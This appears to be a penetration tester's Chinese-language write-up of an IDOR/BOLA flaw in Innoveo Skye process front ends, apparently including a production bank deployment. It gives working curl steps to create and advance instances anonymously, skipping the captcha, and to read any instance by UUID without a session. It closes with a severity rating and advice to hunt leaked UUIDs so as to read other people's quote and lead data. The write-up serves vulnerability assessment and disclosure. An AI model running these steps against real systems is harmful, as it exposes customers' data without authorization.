# Innoveo Skye process 实例匿名读取（UUID 即凭证）

> 缺陷本质：写侧有「会话 + CSRF」双绑定，读侧裸奔。属 BOLA/IDOR，
> 而不是「全站无鉴权」——必须做写侧对照才能这么说。

## 0. 前置

- 目标是 Innoveo Skye 流程引擎前端（页面 JS 中出现 `/api/v2/public/<lang>/<CC>/process`、
  `processTextId`、`modelTextId`；通常挂在 AWS ALB 后）。
- 公网 443 可达，无需账号、无需 Cookie。
- 一个 process uuid。获取方式：① 自己匿名创建（`initProcessAction=SaveInDB`，服务端落库）；
  ② 从业务流程页 URL / Referer / 邮件分享链接里抓。
- 本机挂代理或 fake-ip 时 `curl` 必须 `--noproxy '*'`，否则代理页会造出假 200。

## 1. 取会话与 XSRF（仅创建实例时需要）

```bash
curl -c jar1 -sS "https://<HOST>/" -o /dev/null
TOKEN=$(awk '/XSRF-TOKEN/{print $7}' jar1)
echo "$TOKEN"
# jar1: XSRF-TOKEN=<uuid4>; JSESSIONID=<...>.bradesco-application-prod-1a-1
```

## 2. 匿名创建并落库一个实例

```bash
curl -sS --noproxy '*' -b jar1 -c jar1 -o start.json \
  "https://<HOST>/api/v2/public/<LANG>/<CC>/process/start?processTextId=<PT>&modelTextId=<MT>&activeZone=MyZone&initProcessAction=SaveInDB&redirectToLoad&set=action:0" \
  -H "x-requested-with: XMLHttpRequest" \
  -H "x-xsrf-token: $TOKEN"
```

期望：

```
HTTP/2 200   (~85 KB)
{"uuid":"<UUID>","processObjectId":"<OBJ_ID>","currentStepId":"<PT>:SimulationPlans"}
```

`initProcessAction=SaveInDB` 是关键：不带它实例不持久化，后续 uuid 读不到。

## 3. 匿名推进流程（验证 captcha 不在服务端强制）

```bash
UUID=<UUID>
curl -sS --noproxy '*' -b jar1 -o next1.json \
  -X POST "https://<HOST>/api/v2/public/<LANG>/<CC>/process/$UUID/Next" \
  -H 'Content-Type: application/json' -H 'x-requested-with: XMLHttpRequest' \
  -H "x-xsrf-token: $TOKEN" \
  --data '{"updateMap":{},"lockVersions":[{"id":"_version.<UUID>","version":"<TS>"},{"id":"_version.<OBJ_ID>","version":"<TS>"}]}'
```

`lockVersions` 从 `start.json` 或最近一次 GET 里**原样照抄**，`version` 是服务端时间戳。
期望 `HTTP/2 200`、`currentStepId` 前进（如 `SimulationPlans → Summary`）。
实测未提交任何 reCAPTCHA token 也能推进。

## 4. 核心：读侧无鉴权、不绑定会话

```bash
# 不带任何 Cookie / X-XSRF-Token
curl -sS --noproxy '*' -o g1.json -w '%{http_code} %{size_download}\n' \
  "https://<HOST>/api/v2/public/<LANG>/<CC>/process/$UUID"
```

判据（同时满足）：

- 返回 `200`（不是 401/403/302 到登录页）；
- body 是**完整实例模型**：`currentStepId`、`content`（组件树）、`lockVersions`、
  以及服务端生成的报价/摘要 HTML；
- 推进后再读，返回新状态（`size` 从 ~85 KB 变为 ~27 KB 且 `currentStepId=Summary`）。

跨会话复核（排除同会话缓存）：

```bash
curl -c jar2 -sS "https://<HOST>/" -o /dev/null     # 另一枚 JSESSIONID
curl -sS --noproxy '*' -b jar2 -o g2.json -w '%{http_code}\n' \
  "https://<HOST>/api/v2/public/<LANG>/<CC>/process/$UUID"   # 仍 200，内容一致
```

## 5. 写侧对照：证明是「漏读」而不是全站无鉴权

| 请求 | 期望 |
|---|---|
| jar2 `POST .../process/$UUID/Back` | `500`（~633B），实例状态不变 |
| 零 cookie `POST .../process/$UUID/Next` | `419` + CSRF 错误页 |
| 原会话 jar1 `POST .../process/$UUID/Back` | `200`（~85 KB），回滚到 `SimulationPlans` |

结论：写 = 会话 + CSRF 双绑定，读 = 完全无校验，属访问控制遗漏（BOLA）。

## 6. 存在性 oracle（了解即可）

- 不存在 uuid（如 `00000000-0000-4000-8000-000000000000`）→ `500` + 固定 633B 错误体
- 非法格式（`abc`）→ `400` + 633B
- uuid 为随机 v4，**不可枚举**，只能靠外泄值定向读取。

## 7. 失败/误判常见原因

| 现象 | 原因 |
|---|---|
| 419 + CSRF 页 | 创建/推进时缺 `x-xsrf-token`，或 token 与 jar 不同源 |
| 创建成功但 uuid 读不到 | 未带 `initProcessAction=SaveInDB` |
| Next 返回 409/500 | `lockVersions` 过期，重新 GET 取最新版本号 |
| 路径 404 | `{lang}/{CC}` 大小写不匹配（读侧常见 `/pt/BR/`，写侧 `/pt/br/`），按抓包 JS 常量写 |
| GET 302 到登录页 | 该部署启用了鉴权，本条不适用 |
| 拿到代理错误页的 200 | 加 `--noproxy '*'`（requests 用 `trust_env=False`） |

## 8. 定级与升级

- 单独成立：**low** —— uuid 不可枚举，实例内容是公开可得的模拟报价，无 PII。
- 升级为 high 的条件：业务流把 uuid 暴露到 URL / Referer / 邮件 / 分享链接 / 日志
  → 任何人都能读该实例的报价与留资数据。找 uuid 泄露面比爆破 uuid 更有效。